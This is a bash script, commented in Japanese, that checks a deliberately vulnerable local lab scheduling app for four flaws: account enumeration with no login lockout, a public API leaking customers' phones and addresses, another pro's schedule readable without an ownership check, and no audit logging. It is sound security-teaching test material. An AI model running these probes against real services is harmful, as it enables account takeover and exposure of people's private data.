#!/usr/bin/env bash
# 脆弱性のある構成（main）が持つ4つの構造上の弱点を、自分のラボ（127.0.0.1）に対してだけ検査で確かめる。
# これは学習用の確認スクリプトで、第三者のシステムへ実行してはならない。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21920}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for vulnerable-main readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if [[ -n "$resp" ]]; then
    rc=0
    echo "$resp" | python3 -c '
import json, sys
try:
    d = json.load(sys.stdin)
except Exception:
    sys.exit(2)
if d.get("service") != "jusnity-availability-lab":
    sys.exit(2)
if d.get("variant") != "vulnerable-main":
    v = d.get("variant")
    print(f"ERROR: expected variant=vulnerable-main, got {v!r}", file=sys.stderr)
    sys.exit(3)
' || rc=$?
    if [[ "$rc" -eq 0 ]]; then
      ready_ok=1
      break
    elif [[ "$rc" -eq 3 ]]; then
      exit 1
    fi
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-availability-lab (vulnerable-main) did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

db_count() {
  local out
  out="$(docker compose exec -T db psql -U postgres -d lab_schedule -t -A -c "SELECT count(*) FROM $1;")"
  if [[ ! "$out" =~ ^[0-9]+$ ]]; then
    echo "ERROR: could not read $1 count (got '${out}')" >&2
    exit 1
  fi
  echo "$out"
}
pre_audit="$(db_count access_audit_logs)"
pre_alerts="$(db_count security_alerts)"

echo "=== [1] Login layer: distinct responses for unknown vs. wrong-password, and no lockout ==="
TOKEN="$(python3 - "$BASE_URL" <<'PY'
import json, sys, urllib.error, urllib.request

base = sys.argv[1]

def login(email, password):
    data = json.dumps({"email": email, "password": password}).encode()
    req = urllib.request.Request(f"{base}/api/login", data=data, headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode())

st_unknown, b_unknown = login("does-not-exist@example.invalid", "x")
st_wrong, b_wrong = login("yamada@example.invalid", "wrong-pass")
# 同じアカウントへの連続した誤りがロックされないこと（記録も残っていないこと）を確かめる
for _ in range(6):
    login("yamada@example.invalid", "wrong-pass")
st_ok, b_ok = login("yamada@example.invalid", "demo-pass-c01")

if not (st_unknown == 401 and b_unknown.get("detail") == "unknown_email"):
    sys.exit(f"FAIL: expected enumeration-revealing 401 unknown_email, got {st_unknown} {b_unknown}")
if not (st_wrong == 401 and b_wrong.get("detail") == "wrong_password"):
    sys.exit(f"FAIL: expected distinct wrong_password after repeated failures (no lockout), got {st_wrong} {b_wrong}")
if not (st_ok == 200 and b_ok.get("token")):
    sys.exit(f"FAIL: expected a valid demo customer login to still succeed, got {st_ok} {b_ok}")
print(b_ok["token"])
PY
)"
echo "REPRODUCED [1]: unknown vs wrong-password are distinguishable and repeated failures are never throttled."

echo "=== [2] Availability layer: the public availability API returns full private event rows ==="
curl -fsS -m 5 -H "Authorization: Bearer ${TOKEN}" "${BASE_URL}/api/pros/501/availability" > "$TMP_DIR/avail.json"
python3 - "$TMP_DIR/avail.json" <<'PY'
import json, pathlib, sys
obj = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
events = obj.get("events", [])
if len(events) != 3:
    sys.exit(f"FAIL: expected 3 events for pro 501, got {len(events)}")
first = events[0]
for leaked in ("customer_address", "customer_phone", "request_no", "customer_member_no", "meeting_url"):
    if leaked not in first:
        sys.exit(f"FAIL: expected private field '{leaked}' to leak via availability API")
blob = json.dumps(events, ensure_ascii=False)
if "090-0000-0001" not in blob or "東京都サンプル区1-2-3" not in blob or "渡辺様" not in blob:
    sys.exit("FAIL: expected customer phone/address/surname to leak in availability response")
if "見積訪問 伊藤様" not in blob:
    sys.exit("FAIL: expected external calendar title to leak in availability response")
print("REPRODUCED [2]: availability API leaked phone, address, request/member no, meeting URL and external titles.")
PY

echo "=== [3] Authorization layer: a logged-in customer can read another pro's full schedule ==="
curl -fsS -m 5 -H "Authorization: Bearer ${TOKEN}" "${BASE_URL}/api/pros/502/schedule" > "$TMP_DIR/sched.json"
python3 - "$TMP_DIR/sched.json" <<'PY'
import json, pathlib, sys
obj = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
events = obj.get("events", [])
blob = json.dumps(events, ensure_ascii=False)
if "090-0000-0003" not in blob or "東京都サンプル区3-4-5" not in blob:
    sys.exit("FAIL: expected a non-owner logged-in user to read pro 502's private schedule")
print(f"REPRODUCED [3]: a customer account read pro 502's schedule ({len(events)} events) with no ownership check.")
PY

echo "=== [4] Record layer: no audit row and no security alert were written for any of the above ==="
post_audit="$(db_count access_audit_logs)"
post_alerts="$(db_count security_alerts)"
if [[ "$post_audit" != "$pre_audit" ]]; then
  echo "FAIL: expected 0 new audit logs on vulnerable main (pre=${pre_audit}, post=${post_audit})" >&2
  exit 1
fi
if [[ "$post_alerts" != "$pre_alerts" ]]; then
  echo "FAIL: expected 0 new security alerts on vulnerable main (pre=${pre_alerts}, post=${post_alerts})" >&2
  exit 1
fi
echo "REPRODUCED [4]: access_audit_logs and security_alerts stayed empty (no record of access or repeated failures)."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
